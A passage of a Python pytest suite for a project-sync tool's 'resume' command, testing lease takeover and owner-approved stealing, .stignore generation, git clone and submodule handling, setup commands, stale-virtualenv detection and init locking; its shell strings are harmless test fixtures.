def test_a_resume_takes_the_lease_by_cas_and_steals_it_only_by_the_owners_words(lab, taker, capsys, state):
    change(lab, OTHER, 2)  # a machine that never handed off holds it
    if state == "bare":
        assert cli.main(["resume", "--steal"]) == 2
        assert (
            capsys.readouterr().err
            == "steward resume: usage error: --steal needs --reason <the owner's words>\n"
        )
        return
    if state == "held":
        said = resume(capsys, code=1).err
        assert re.fullmatch(
            f"steward resume: LEASE: held by {OTHER} since {SINCE} \\(epoch 2\\); hand it off there with "
            "`steward handoff`, or, if that machine is gone for good, only with the owner's explicit OK, "
            '`steward resume --steal --reason "<the owner\'s words>"`; `steward resume` again is safe\n',
            said,
        )
        assert commit(lab.origin)[1][2:4] == [f"host: {OTHER}", "epoch: 2"] and not logged(
            taker, "run.started"
        )
        return
    resume(capsys, "--steal", "--reason", "the owner: the desktop died")
    assert commit(lab.origin)[1][2:5] == [f"host: {TAKER}", "epoch: 3", "reason: the owner: the desktop died"]
    assert len(logged(taker, "lease.stolen")) == 1
    # The old run, which no handoff ended, is recorded ended once; the new one is this host's, which a run
    # again keeps
    ended = [{"run": None, "host": OTHER, "epoch": 2}]
    assert [event["data"] for event in logged(taker, "run.ended")] == ended
    resume(capsys)
    assert [event["data"] for event in logged(taker, "run.ended")] == ended
    (started,) = logged(taker, "run.started")
    assert started["data"] == {"run": None, "backend": "plain"} and started["epoch"] == 3


def test_a_resume_takes_only_the_lease_its_sync_check_read(lab, taker, capsys, monkeypatch):
    # Between step 2's check, of the lab's release whose event synced, and step 3's take, another machine's
    # release lands whose event has not: the take, after the lease checked, refuses, and takes nothing
    checked = resume_module._released

    def released(*args):
        found = checked(*args)
        change(lab, OTHER, 2, released=True, hlc="1777000000000-0000")
        return found

    monkeypatch.setattr(resume_module, "_released", released)
    said = resume(capsys, code=1).err
    assert re.fullmatch(
        f"steward resume: LEASE: it changed on origin after resume checked it, so resume took nothing: it is "
        f"released by {OTHER} at {SINCE} \\(epoch 2\\) now; run resume again, which checks it again; "
        "`steward resume` again is safe\n",
        said,
    )
    assert commit(lab.origin)[1][2:4] == [f"host: {OTHER}", "epoch: 2"] and not logged(taker, "lease.taken")
    assert not logged(taker, "run.started")


@pytest.mark.parametrize("state", ["read", "logged"])
def test_a_resume_names_the_lease_in_each_refusal_once_its_take_landed(
    lab, taker, capsys, monkeypatch, state
):
    take, current, once = lease.take, lease.current, lease._once
    if state == "read":  # the read of the lease after the take fails, as origin stops answering
        taken = []
        monkeypatch.setattr(lease, "take", lambda *args, **kwargs: taken.append(1) or take(*args, **kwargs))

        def read(*args, **kwargs):
            if taken:
                raise dispatch.Refused("origin does not answer")
            return current(*args, **kwargs)

        monkeypatch.setattr(lease, "current", read)
        cause = "origin does not answer"
    else:  # the write of its event here fails once the push landed

        def unwritten(*args):
            raise OSError(errno.EIO, "Input/output error")

        monkeypatch.setattr(lease, "_once", unwritten)
        cause = "[Errno 5] Input/output error"
    assert resume(capsys, code=1).err == f"steward resume: {cause}{HELD}{AGAIN}\n"
    assert commit(lab.origin)[1][2:4] == [f"host: {TAKER}", "epoch: 2"]
    for name, original in (("take", take), ("current", current), ("_once", once)):
        monkeypatch.setattr(lease, name, original)
    resume(capsys)  # here already: its change logged once
    assert len(logged(taker, "lease.taken")) == 1


def test_a_takeover_after_a_takeover_records_the_end_of_the_run_it_took_over_from(
    lab, taker, capsys, monkeypatch
):
    # The taker resumes after the lab's machine, ending its run; then a third machine takes the lease by the
    # owner's steal, from the root Syncthing brought it: the taker's run is ended, as no event of its ends it
    resume(capsys)
    third = lab.projects / "third"
    left = shutil.ignore_patterns("local", "app", ".git")
    shutil.copytree(taker, third, symlinks=True, ignore=left)
    (third / "local").mkdir()
    (third / "local" / "host-id").write_text("third\n")
    monkeypatch.chdir(third)
    resume(capsys, "--steal", "--reason", "the owner: the taker died")
    ended = [event["data"] for event in logged(third, "run.ended")]
    held = ((host(lab.root), 1), (TAKER, 2))  # the lab's run, ended by the taker, then the taker's
    assert ended == [{"run": None, "host": holder, "epoch": epoch} for holder, epoch in held]


def test_a_resume_registers_each_project_under_projects_by_a_bounded_scan_and_writes_its_stignore(
    lab, taker, capsys
):
    def made(path, toml=None):
        path.mkdir(parents=True, exist_ok=True)
        if toml is not None:
            (path / "project.toml").write_text(toml)
        return path

    projects = lab.projects
    made(projects / "group" / "nested", '[[repos]]\nname = "web"\nslug = "kulmin/web"\n')
    made(projects / "keep" / "repo" / ".git")  # a checkout that is no project: excluded whole, never entered
    made(projects / "keep" / "repo" / "inner", "")
    made(projects / "odd[1]" / ".git")
    made(projects / "group" / "node_modules" / "x", "")
    made(projects / "group" / "src" / "y", "")  # a root under a src/ of no project is found
    made(projects / ".stversions" / "project", "[[repos]\n")  # Syncthing's old copy of a project.toml
    # A link to a directory outside, a project's: never entered, as nothing outside ~/Projects syncs there
    outside = made(lab.tmp / "outside", '[[repos]]\nname = "out"\nslug = "kulmin/out"\n')
    (projects / "linked").symlink_to(outside)
    resume(capsys)
    lines = [line for line in (projects / ".stignore").read_text().splitlines() if not line.startswith("//")]
    assert lines == [
        *(f"(?d)**/{name}" for name in TREE),
        "**/.git",
        "**/*.db-wal",
        "**/*.db-shm",
        "/group/nested/.git",
        "/group/nested/.git.partial",
        "/group/nested/src/web",
        "/group/nested/src/.web.clone",
        "/group/nested/local",
        "/group/src/y/.git",
        "/group/src/y/.git.partial",
        "/group/src/y/local",
        "/project/.git",
        "/project/.git.partial",
        "/project/src/app",
        "/project/src/.app.clone",
        "/project/local",
        "/steward/.git",
        "/steward/.git.partial",
        "/steward/src/steward",
        "/steward/src/.steward.clone",
        "/steward/local",
        "/keep/repo",
        "/odd\\[1\\]",
    ]
    found = {projects / name for name in ("group/nested", "group/src/y", "project", "steward")}
    assert set(project.registered(os.environ)) == {lab.root, *found}


@pytest.mark.parametrize("state", ["sibling", "event"])
def test_a_resume_reads_each_value_of_a_synced_or_owners_file_by_its_type(lab, taker, capsys, state):
    if state == "sibling":  # another project's, whose repo name is a list: refused before anything is written
        toml_path = lab.projects / "other" / "project.toml"
        toml_path.parent.mkdir()
        toml_path.write_text('[[repos]]\nname = ["app"]\nslug = "kulmin/app"\n')
        assert resume(capsys, code=1).err == (
            f"steward resume: steward cannot read the repos of {toml_path}: {toml_path}: repos[0].name must "
            f"be a str, not list{AGAIN}\n"
        )
        assert not (lab.projects / ".stignore").exists()
        return
    # The last holder's run.started at the epoch it held, synced here, whose run is a list: an invalid line,
    # named, so the run.ended resume writes of that run holds nothing of it
    data = {"run": ["x"], "backend": "plain"}
    started = events.append(lab.root, "run.started", actor="root", data=data, environ=os.environ, epoch=1)
    sync(lab)
    day = events.log_dir(taker) / host(lab.root) / f"{events.Hlc.parse(started['hlc']).date()}.jsonl"
    assert f"steward: skipped an invalid line in {day}, line " in resume(capsys).err
    assert [event["data"] for event in logged(taker, "run.ended")] == [
        {"run": None, "host": host(lab.root), "epoch": 1}
    ]


def submodule(lab):
    """A submodule `sub` on origin's main, from a bare repo of its own by a relative URL, which holds one of
    its own, `inner`, the same way: each resolves against the remote of the checkout that holds it, GitHub's,
    which the test HOME's git config sends to the bare repo."""
    for name in ("inner", "sub"):
        bare, seed = lab.tmp / f"{name}.git", lab.tmp / f"{name}-seed"
        rewrite = f"url.{bare.with_suffix('')}.insteadOf"
        git("config", "--global", rewrite, f"https://github.com/kulmin/{name}", cwd=lab.tmp)
        git("init", "--quiet", "--bare", "--initial-branch=main", str(bare), cwd=lab.tmp)
        git("config", "uploadpack.allowFilter", "true", cwd=bare)  # as GitHub's origin does
        git("clone", "--quiet", str(bare), str(seed), cwd=lab.tmp)
        (seed / "inside").write_text(f"{name}\n")
        git("add", "inside", cwd=seed)
        if name == "sub":
            add = ("-c", "protocol.file.allow=always", "submodule", "add", "--quiet")
            git(*add, "../inner.git", "inner", cwd=seed)
        git("commit", "--quiet", "-m", name, cwd=seed)
        git("push", "--quiet", "origin", "HEAD:main", cwd=seed)
    git("fetch", "--quiet", "origin", "main", cwd=lab.seed)
    git("checkout", "--quiet", "--detach", "FETCH_HEAD", cwd=lab.seed)
    git(
        "-c",
        "protocol.file.allow=always",
        "submodule",
        "add",
        "--quiet",
        "../sub.git",
        "sub",
        cwd=lab.seed,
    )
    git("commit", "--quiet", "-m", "with sub", cwd=lab.seed)
    git("push", "--quiet", "origin", "HEAD:main", cwd=lab.seed)


def moved(lab, *names):
    """The submodule's origin, then the app's main moved to it: a commit of its own of each of `names` (a
    file and its content), then one that removes them, as a fetch by a filter then lacks their blobs."""
    seed = lab.tmp / "sub-seed"
    for name, content in names:
        (seed / name).write_bytes(content)
    git("add", ".", cwd=seed)
    git("commit", "--quiet", "-m", "added", cwd=seed)
    git("rm", "--quiet", *(name for name, _ in names), cwd=seed)
    git("commit", "--quiet", "-m", "removed", cwd=seed)
    git("push", "--quiet", "origin", "HEAD:main", cwd=seed)
    git("fetch", "--quiet", "origin", "main", cwd=lab.seed / "sub")
    git("checkout", "--quiet", "--detach", "FETCH_HEAD", cwd=lab.seed / "sub")
    git("commit", "--quiet", "-am", "sub moved", cwd=lab.seed)
    git("push", "--quiet", "origin", "HEAD:main", cwd=lab.seed)


@pytest.mark.parametrize(
    "state",
    [
        "cloned",
        "fetched",
        "decoy",
        "included",
        "moved",
        "owners",
        "setup",
        "unlooked",
        "file",
        "renamed",
        "unnamed",
        "mirrored",
    ],
)
def test_a_resume_clones_or_fetches_each_repo_initialises_its_submodules_and_runs_its_setup(
    lab, taker, capsys, state
):
    app = taker / "src" / "app"
    submodule(lab)
    fork = f"file://{lab.tmp / 'fork.git'}"
    if state in ("fetched", "decoy", "unnamed", "mirrored"):  # here already, its submodule not initialised
        git("clone", "--quiet", "https://github.com/kulmin/app.git", str(app), cwd=lab.tmp)
        git("commit", "--quiet", "--allow-empty", "-m", "later", cwd=lab.seed)  # behind origin
    if state == "unnamed":  # the owner named origin otherwise: refused by the command that names it again
        git("remote", "rename", "origin", "upstream", cwd=app)
        set_url = f"git -C {app} config remote.origin.url https://github.com/kulmin/app.git"
        assert resume(capsys, code=1).err == (
            f"steward resume: the config git reads in {app} names no URL for origin, which steward asks "
            f"GitHub by; set GitHub's, `{set_url}`{AGAIN}\n"
        )
        git(*set_url.split()[1:], cwd=app)  # which then passes
    elif state == "mirrored":  # a second URL, against which git would resolve a submodule's relative URL
        git("remote", "set-url", "--add", "origin", f"file://{lab.tmp / 'mirror'}", cwd=app)
        assert resume(capsys, code=1).err == (
            f"steward resume: origin has 2 URLs in the config git reads in {app}, so which one a submodule's "
            f"relative URL resolves against is ambiguous; keep one, `git -C {app} config --show-origin "
            f"--get-all remote.origin.url` naming the file of each{HELD}{AGAIN}\n"
        )
        assert not (app / "sub" / "inside").exists()
        return
    elif state == "renamed":  # the owner's git names a clone's remote otherwise
        git("config", "--global", "clone.defaultRemoteName", "upstream", cwd=lab.tmp)
    elif state == "fetched":  # which the owner points at their fork in a file their config includes
        git("clone", "--quiet", "--bare", str(lab.tmp / "sub.git"), str(lab.tmp / "fork.git"), cwd=lab.tmp)
        (lab.tmp / "owner.inc").write_text(f'[submodule "sub"]\n\turl = {fork}\n')
        git("config", "include.path", str(lab.tmp / "owner.inc"), cwd=app)
        git("push", "--quiet", "origin", "HEAD:main", cwd=lab.seed)
    elif state == "decoy":  # origin's branch gone, and a tag whose name ends in the branch's full name
        before = git("rev-parse", "refs/remotes/origin/main", cwd=app)
        git("push", "--quiet", "origin", "HEAD:refs/tags/refs/heads/main", cwd=lab.seed)
        git("update-ref", "-d", "refs/heads/main", cwd=lab.origin)
        assert resume(capsys, code=1).err == (
            "steward resume: origin has no ref of the exact name steward fetches; push it, or name one "
            f"origin has{HELD}{AGAIN}. The ref: refs/heads/main\n"
        )
        assert git("rev-parse", "refs/remotes/origin/main", cwd=app) == before
        return
    elif state == "included":  # resumed, then the owner's submodule config takes its origin from an include
        # of theirs, and the submodule's own is gone, as never initialised: its git asks that origin
        resume(capsys)
        git("submodule", "deinit", "--quiet", "--force", "inner", cwd=app / "sub")
        shutil.rmtree(app / ".git" / "modules" / "sub" / "modules" / "inner")
        url = git("config", "remote.origin.url", cwd=app / "sub")
        git("config", "--unset", "remote.origin.url", cwd=app / "sub")
        (lab.tmp / "sub.inc").write_text(f'[remote "origin"]\n\turl = {url}\n')
        git("config", "include.path", str(lab.tmp / "sub.inc"), cwd=app / "sub")
    elif state == "moved":  # resumed, then the submodule moves on origin, which the owner merges
        resume(capsys)
        moved(lab, ("gone", b"gone\n"))
        resume(capsys)
        git("merge", "--quiet", "--ff-only", "origin/main", cwd=app)
    elif state == "owners":  # resumed, then the owner points the submodule at their fork and turns it off
        resume(capsys)
        owners = {"submodule.sub.url": fork, "submodule.sub.active": "false"}
        for key, value in owners.items():
            git("config", key, value, cwd=app)
    setup = "echo it failed >&2; exit 4" if state == "setup" else 'touch "$PWD/ran"'
    toml(lab, 'setup = ""', f"setup = {json.dumps(setup)}")
    locked = lab.projects / "locked"
    if state == "unlooked":
        locked.mkdir(mode=0)
    elif state == "file":  # the arbiter's place, a link, which the block excludes by its path alone
        app.parent.mkdir(exist_ok=True)
        app.symlink_to(lab.tmp / "nowhere")
    try:
        said = resume(capsys, code=1 if state in ("setup", "unlooked", "file") else 0)
    finally:
        if state == "unlooked":
            locked.chmod(0o755)
    again = "; `steward resume` again is safe"
    if state == "setup":
        assert said.err == (
            f"steward resume: repo app's setup exited 4 in {app}; correct what it said above{HELD}{again}. "
            f"Its setup: {setup}\n"
        )
        return
    if state == "file":
        assert said.err == f"steward resume: {linked(app)}{again}\n"
        assert app.is_symlink() and not (lab.tmp / "nowhere").exists()
        return
    if state == "unlooked":
        assert said.err == (
            f"steward resume: steward cannot look at {locked} (Permission denied), so it cannot tell what is "
            f"there; make it readable by you{again}\n"
        )
        assert taker not in project.registered(os.environ)
        return
    if state == "owners":  # each as the owner set it
        assert {key: git("config", key, cwd=app) for key in owners} == owners
        return
    main = git("rev-parse", "main", cwd=lab.origin)
    assert git("rev-parse", "refs/remotes/origin/main", cwd=app) == main
    assert (app / "sub" / "inside").read_text() == "sub\n" and (app / "ran").exists()
    assert (app / "sub" / "inner" / "inside").read_text() == "inner\n"  # each of its own too
    assert not git("submodule", "status", cwd=app).startswith("-")  # initialised, as the owner's git sees it
    assert not (app.parent / ".app.clone").exists()
    for each in (app, app / "sub"):  # whole, with no filter: the owner's git reads every object
        git("status", cwd=each)
        git("log", "--patch", "--all", cwd=each)
    assert git("rev-parse", "HEAD", cwd=app / "sub") == git("rev-parse", "main", cwd=lab.tmp / "sub.git")
    if (
        state == "renamed"
    ):  # origin, as each read of steward's names it, and the submodule's as the owner's git
        assert (git("remote", cwd=app), git("remote", cwd=app / "sub")) == ("origin", "upstream")
    if state == "fetched":  # cloned from the owner's fork, as their git reads it, which stays theirs
        assert git("config", "remote.origin.url", cwd=app / "sub") == fork
        assert git("config", "submodule.sub.url", cwd=app) == fork
    else:  # each relative URL resolved against the remote of the checkout that holds it, by the owner's git
        assert git("config", "submodule.sub.url", cwd=app) == "https://github.com/kulmin/sub.git"
        assert git("config", "submodule.inner.url", cwd=app / "sub") == "https://github.com/kulmin/inner.git"


@pytest.mark.parametrize(
    ("case", "clones", "named"),
    [  # where the old path is, against the root; where the clone's venvs were made; which venvs resume names
        ("old path gone", "old", "all"),
        ("old path holds another directory", "old", "all"),
        ("made here", "root", "parked"),
        ("old path a link to the root", "old", "none"),
        ("root below the old path", "root", "parked"),
        ("root above the old path", "root", "parked"),
    ],
)
def test_a_resume_on_a_moved_root_names_each_virtualenv_made_at_the_old_path_and_skips_its_clones_setup(
    lab, taker, capsys, case, clones, named
):
    # The root moved here from `old` (#626), carrying the virtualenvs made there, whose scripts name their
    # interpreter at the old path: the clone's, where made there, by pip's `#!/bin/sh` trampoline, as for
    # a path with a space, in `.venv`, a `#!` line in the owner's `docs/.venv` and `activate` alone in
    # `docs/my api/.venv`, below it, whose line quotes it; a parked lane's, its whole tree, which only
    # `activate` names, with no `/` after it, as one made `--without-pip` or by uv, and another inside it;
    # and one outside, which a lane's worktree that is a link and a link in the clone lead to. A lane
    # started since has its own, made here. The setup makes `.venv` again in place, which leaves its script
    # as it is, then runs it: before #626 it ended in a bare exit 127. Resume changes no venv and prints no
    # command: it names each made under the old path, and skips the setup of a clone that holds one; else
    # it runs it. Where the old path leads to the root, every script made there runs, so it names none.
    # Where it is above or below the root, a venv made here names a path under it too, and is never named
    old, app = Path("/", *taker.parts[-2:]), taker / "src" / "app"  # a whole-path suffix of the root
    if case == "old path a link to the root":
        (old := lab.tmp / "was").symlink_to(taker)
    elif case == "old path holds another directory":
        (old := lab.tmp / "was").mkdir()
    elif case == "root below the old path":
        old = taker.parent
    elif case == "root above the old path":
        old = taker / "src"
    clones = old if clones == "old" else taker
    git("clone", "--quiet", "https://github.com/kulmin/app.git", str(app), cwd=lab.tmp)
    (taker / "local" / move.MOVED).write_text(str(old))
    parked, live = (dispatch.worktrees_dir(taker) / lane for lane in ("lane_parked", "lane_live"))
    for lane in (parked, live):
        lanes.write_record(taker, lane.name, {"backend": "plain", "kind": "author", "repo": "app"})
    trampoline = "#!/bin/sh\n'''exec' \"{}/bin/python3\" \"$0\" \"$@\"\n' '''\n"
    stale = (app / ".venv", app / "docs" / ".venv", app / "docs" / "my api" / ".venv", parked, parked / "sub")
    activate = "VIRTUAL_ENV='{}'\nexport VIRTUAL_ENV\n"
    for env, made, name, script in (
        (stale[0], clones, "tool", trampoline),
        (stale[1], clones, "tool", "#!{}/bin/python3\n"),
        (stale[2], clones, "activate", activate),
        (stale[3], old, "activate", activate),
        (stale[4], old, "tool", "#!{}/bin/python3\n"),
        (live / ".venv", taker, "tool", "#!{}/bin/python3\n"),
    ):
        subprocess.run([sys.executable, "-m", "venv", "--without-pip", str(env)], check=True)
        (env / "bin" / name).write_text(script.format(made / env.relative_to(taker)))
        (env / "bin" / name).chmod(0o755)
    shutil.copytree(stale[3], elsewhere := lab.tmp / "elsewhere" / ".venv", symlinks=True)
    (dispatch.worktrees_dir(taker) / "lane_link").symlink_to(elsewhere.parent)
    (app / "linked").symlink_to(elsewhere.parent)
    lanes.write_record(taker, "lane_link", {"backend": "plain", "kind": "author", "repo": "app"})
    setup = f"{sys.executable} -m venv --without-pip .venv && .venv/bin/tool"
    toml(lab, 'setup = ""', f"setup = {json.dumps(setup)}")

    def venvs():  # every file of each, by its bytes, and every link, by where it leads
        envs = (*stale, live / ".venv", elsewhere)
        paths = (path for env in envs for path in env.rglob("*") if not path.is_dir() or path.is_symlink())
        return {path: os.readlink(path) if path.is_symlink() else path.read_bytes() for path in paths}

    before = venvs()
    said = resume(capsys).out
    assert [line for line in said.splitlines() if "a virtualenv made under" in line] == [
        f"todo: {init.quoted(env)}, a virtualenv made under {old}, where the root was, so its scripts fail "
        "here: make it again, with the repo's setup or by hand"
        for env in {"all": stale, "parked": stale[3:], "none": ()}[named]
    ]
    assert "`" not in said  # no printed line gives a command, as steward prints each in backquotes
    if named != "all":
        assert f"setup: ran repo app's in {app}\n" in said
        return
    assert (
        f"setup: skipped repo app's in {app}, as it may run the scripts of a virtualenv named above, whose "
        "interpreter is gone\n"
    ) in said
    assert "its setup run, but for each setup skipped above\n" in said
    assert venvs() == before


def test_a_resume_makes_each_repository_and_clone_under_inits_lock(lab, taker, capsys, monkeypatch):
    # An init on this host stages the same clone, or the root's repository, under the same name: each of
    # resume's makes holds init's lock, so neither deletes the other's staging nor renames it into place
    # (#573).
    lock = project.registry_path(os.environ).with_name("init.lock")
    made = []

    def locked(make):
        def probed(*args):
            with lock.open("rb") as file:  # a second open's flock conflicts with this process's own
                try:
                    fcntl.flock(file, fcntl.LOCK_EX | fcntl.LOCK_NB)
                except BlockingIOError:
                    made.append((make.__name__, True))
                else:
                    made.append((make.__name__, False))
            return make(*args)

        return probed

    monkeypatch.setattr(repositories, "clone", locked(repositories.clone))
    monkeypatch.setattr(repositories, "make_root", locked(repositories.make_root))
    resume(capsys)
    assert {name for name, _ in made} == {"clone", "make_root"}
    assert all(held for _, held in made), made


@pytest.mark.parametrize("state", ["off", "unmatched", "none", "branch", "local", "nested"])
def test_a_resume_leaves_each_submodule_the_owner_keeps_as_it_is_and_says_why(lab, taker, capsys, state):
    app = taker / "src" / "app"
    sub = app / "sub"
    submodule(lab)
    # Each setting as the owner's git reads it, from a file their config includes too
    included = lab.tmp / "owner.inc"
    if state in ("unmatched", "branch", "local"):  # beside another, which this run updates: that one alone
        add = ("-c", "protocol.file.allow=always", "submodule", "add", "--quiet")
        git(*add, f"file://{lab.tmp / 'inner.git'}", "two", cwd=lab.seed)
        git("commit", "--quiet", "-m", "with two", cwd=lab.seed)
        git("push", "--quiet", "origin", "HEAD:main", cwd=lab.seed)
    if state in ("off", "unmatched"):  # here already, never initialised, which the owner turned off
        git("clone", "--quiet", "https://github.com/kulmin/app.git", str(app), cwd=lab.tmp)
        if state == "off":  # by a conditional include of theirs
            included.write_text('[submodule "sub"]\n\tactive = false\n')
            git("config", f"includeIf.gitdir:{app}/.git.path", str(included), cwd=app)
        else:
            git("config", "submodule.active", "two", cwd=app)
        why = {
            "off": "the owner turned it off (submodule.sub.active is false)",
            "unmatched": "the owner's submodule.active does not match it",
        }[state]
        assert f"submodules: {sub} is left as it is: {why}\n" in resume(capsys).out
        assert not (sub / "inside").exists()
        if state == "off":  # and the owner's setting still decides, with no key of steward's after it
            assert git("config", "--type=bool", "submodule.sub.active", cwd=app) == "false"
        else:  # by the owner's pathspec alone: no key of its own outranks it
            assert (app / "two" / "inside").read_text() == "inner\n"
            assert "submodule.two.active" not in git("config", "--list", cwd=app)
        return
    resume(capsys)  # checked out at the commit the app records
    if state == "nested":  # the owner's setting in the submodule's own config, for its own submodule
        git("config", "submodule.inner.update", "none", cwd=sub)
        own = git("rev-parse", "--path-format=absolute", "--git-path", "config", cwd=sub)
        why = f"submodule.inner.update is none in {own}"
        assert f"submodules: {sub / 'inner'} is left as it is: {why}\n" in resume(capsys).out
        return
    if state == "none":  # by an include of theirs, the value the .gitmodules one is too
        included.write_text('[submodule "sub"]\n\tupdate = none\n')
        git("config", "include.path", str(included), cwd=app)
        git("config", "--file", ".gitmodules", "submodule.sub.update", "none", cwd=app)
    elif state == "branch":  # with a tag of its name: the branch is `mine`, never `heads/mine`
        git("switch", "--quiet", "--create", "mine", cwd=sub)
        git("tag", "mine", cwd=sub)
    else:  # a commit of the owner's own, on no branch
        git("commit", "--quiet", "--allow-empty", "-m", "mine", cwd=sub)
    held = git("rev-parse", "HEAD", cwd=sub)
    moved(
        lab, ("gone", b"gone\n")
    )  # the app's main records the submodule's next commit, which the owner merges
    git("fetch", "--quiet", "--no-recurse-submodules", "origin", cwd=app)
    git("merge", "--quiet", "--ff-only", "origin/main", cwd=app)
    why = {
        "none": f"submodule.sub.update is none in {included}",
        "branch": "its HEAD is on the owner's branch mine",
        "local": f"its HEAD, {held[:12]}, holds commits no remote-tracking branch there has",
    }[state]
    assert f"submodules: {sub} is left as it is: {why}\n" in resume(capsys).out
    head = (git("rev-parse", "HEAD", cwd=sub), git("rev-parse", "--symbolic-full-name", "HEAD", cwd=sub))
    assert head == (held, "refs/heads/mine" if state == "branch" else "HEAD")


@pytest.mark.parametrize(
    "state",
    [
        "merge",
        "rebase",
        "overridden",
        "command",
        "nested",
        "fresh merge",
        "fresh rebase",
        "fresh owned rebase",
        "fresh none",
    ],
)
def test_a_resume_moves_a_submodule_only_by_the_update_mode_git_takes(lab, taker, capsys, state):
    # Git's update takes the owner's submodule.<name>.update, else the .gitmodules one, and checks out one it
    # clones for merge or rebase, never for none: resume runs no merge, rebase or command of theirs in one
    # that is checked out, and names the key, its value and the file git reads it from, never who wrote it
    app = taker / "src" / "app"
    level, name = (app / "sub", "inner") if state == "nested" else (app, "sub")
    mode = {"command": "!false", "fresh none": "none"}.get(state, "rebase" if "rebase" in state else "merge")
    gitmodules, sub = level / ".gitmodules", level / name  # the .gitmodules of the checkout that holds it
    submodule(lab)
    if state.startswith("fresh"):  # here already, its submodule not yet checked out
        git("clone", "--quiet", "https://github.com/kulmin/app.git", str(app), cwd=lab.tmp)
        git("config", "--file", ".gitmodules", "submodule.sub.update", mode, cwd=app)
        if state == "fresh owned rebase":  # the owner's own key, which git's --init leaves as it is
            git("config", "submodule.sub.update", mode, cwd=app)
        said = resume(capsys).out
        if mode == "none":
            assert (
                f"submodules: {sub} is left as it is: submodule.sub.update is none in {gitmodules}\n" in said
            )
            assert not (sub / "inside").exists()
            return
        assert (sub / "inside").read_text() == "sub\n"  # git's --init copied the mode, unless one was there
        if state == "fresh merge":  # which stays there as upstream's .gitmodules moves on
            git("config", "--file", ".gitmodules", "submodule.sub.update", "rebase", cwd=app)
    else:
        resume(capsys)
        git("config", "--file", ".gitmodules", f"submodule.{name}.update", mode, cwd=level)
    if state in ("overridden", "command"):  # by the owner's key, which git takes before the .gitmodules one
        git("config", f"submodule.{name}.update", "checkout" if state == "overridden" else mode, cwd=level)
    # The level records a commit the submodule's HEAD has diverged from, which a remote-tracking branch holds
    base, made = git("rev-parse", "HEAD", cwd=sub), {}
    for each in ("recorded", "held"):
        git("checkout", "--quiet", "--detach", base, cwd=sub)
        (sub / each).write_text(f"{each}\n")
        git("add", each, cwd=sub)
        git("commit", "--quiet", "-m", each, cwd=sub)
        made[each] = git("rev-parse", "HEAD", cwd=sub)
    git("update-ref", "refs/remotes/origin/held", made["held"], cwd=sub)
    git("update-index", "--cacheinfo", f"160000,{made['recorded']},{name}", cwd=level)
    said = resume(capsys).out
    if state == "overridden":
        assert git("rev-parse", "HEAD", cwd=sub) == made["recorded"]
        return
    where = app / ".git" / "config" if state == "command" or state.startswith("fresh") else gitmodules
    assert f"submodules: {sub} is left as it is: submodule.{name}.update is {mode} in {where}\n" in said
    assert git("rev-parse", "HEAD", cwd=sub) == made["held"]  # no merge or rebased commit, none begun


def test_a_resume_walks_a_chain_of_directories_deeper_than_pythons_recursion_limit(lab, taker, capsys):
    # Python 3.11's os.walk, which CI runs, recurses once per level: each walk of resume's goes by a stack, of
    # the root's synced files and its rules/ (init's), of ~/Projects, of the tool's git directory, which a
    # lane writes, and of each clone for a virtualenv made where a moved root was (`_stale`), so none raises
    needs("paths past 1024 bytes")
    app = taker / "src" / "app"
    git("clone", "--quiet", "https://github.com/kulmin/app.git", str(app), cwd=lab.tmp)
    (taker / "local" / move.MOVED).write_text(str(lab.tmp / "gone"))
    chains = [taker / "rules" / "deep", lab.projects / "elsewhere", lab.tool / ".git" / "deep", app / "deep"]
    try:
        for at in chains:
            os.mkdir(at)
            for _ in range(1500):  # one level at a time: pathlib's and os's mkdir recurse on 3.11 too
                os.mkdir(at := at / "d")
        resume(capsys)
    finally:
        for at in chains:
            dispatch.delete(at)


def test_a_resume_excludes_from_the_sync_what_it_makes_before_it_makes_it(lab, taker, capsys, fake_bin):
    # What .stignore excludes as step 1 asks origin for the tool's tip, and as the arbiter's clone, in step 2,
    # starts: each name a clone takes, and `local/`
    seen, ignores = lab.tmp / "seen", lab.projects / ".stignore"
    names = ("/project/src/app", "/project/src/.app.clone", "/project/local", "/steward/local")
    look = f'grep -cxF {" ".join(f"-e {name}" for name in names)} "{ignores}" 2>/dev/null'
    write_script(
        fake_bin / "git",
        f'case " $* " in *" ls-remote "*kulmin/steward*|*" clone "*kulmin/app*) echo "$({look})" >> "{seen}"'
        f' ;; esac\nexec {shutil.which("git")} "$@"',
    )
    resume(capsys)
    assert seen.read_text().split() == ["4", "4"] and (taker / "src" / "app" / ".git").is_dir()


def test_a_projects_block_at_the_top_of_projects_is_anchored_there():
    # A project.toml in ~/Projects itself, which the scan takes as a project: its lines name `/local`, as
    # Syncthing matches no `/./local`
    block = ignores({PurePosixPath(): {"app"}}, [])
    assert "\n/.git\n/.git.partial\n/src/app\n/src/.app.clone\n/local\n" in block and "/./" not in block


def test_a_resume_refuses_a_root_its_scan_of_projects_does_not_reach(lab, taker, capsys, monkeypatch):
    # Under a `node_modules/`, which the bounded scan never enters: no block would exclude what resume makes
    hidden = lab.projects / "node_modules" / "project"
    shutil.copytree(taker, hidden, symlinks=True)
    monkeypatch.chdir(hidden)
    said = resume(capsys, code=1).err
    assert said == (
        f"steward resume: steward's scan of {lab.projects} does not reach {hidden}, as it enters no project, "
        "checkout, .git or node_modules on its way, so no block of .stignore would exclude what "
        f"steward makes there; move the project where the scan reaches it{AGAIN}\n"
    )
    assert not (lab.projects / ".stignore").exists() and not (hidden / "local" / "installed").exists()


def test_a_resume_refuses_a_line_break_in_any_name_of_a_projects_path(lab, taker, capsys):
    group = lab.projects / "group\nbreak"  # in an ancestor of the project: its every line would split
    (group / "app").mkdir(parents=True)
    (group / "app" / "project.toml").write_text("")
    said = resume(capsys, code=1).err
    assert said == (
        f"steward resume: {lab.projects}/group\\nbreak holds a line break in its name, which no .stignore "
        f"line can hold; rename it{AGAIN}\n"
    )
    assert not (lab.projects / ".stignore").exists()


@pytest.mark.parametrize(
    "state",
    [
        "owners",
        "escaped",
        "broken",
        "twice",
        "reversed",
        "included",
        "nested",
        "suffix",
        "checkout",
        "spaced",
        "below",
        "whole",
        "shut",
    ],
)
def test_a_resume_writes_only_its_own_block_of_the_stignore_and_keeps_every_line_of_the_owners(
    lab, taker, capsys, state
):
    path = lab.projects / ".stignore"
    owners = b"// the owner's\r\n#include more.stignore\n!/project/keep\n\xff/odd"  # no line break at its end
    begin, end = (marker + b"\n" for marker in (BEGIN, END))
    if state == "owners":  # no markers: the block comes first, before any `!` line of the owner's
        path.write_bytes(owners)
        resume(capsys)
        first = path.read_bytes()
        assert first.startswith(begin) and first.endswith(end + owners) and b"\n/project/local\n" in first
        # A run again adds the line the block lacks, after the projects' others, and keeps every byte there is
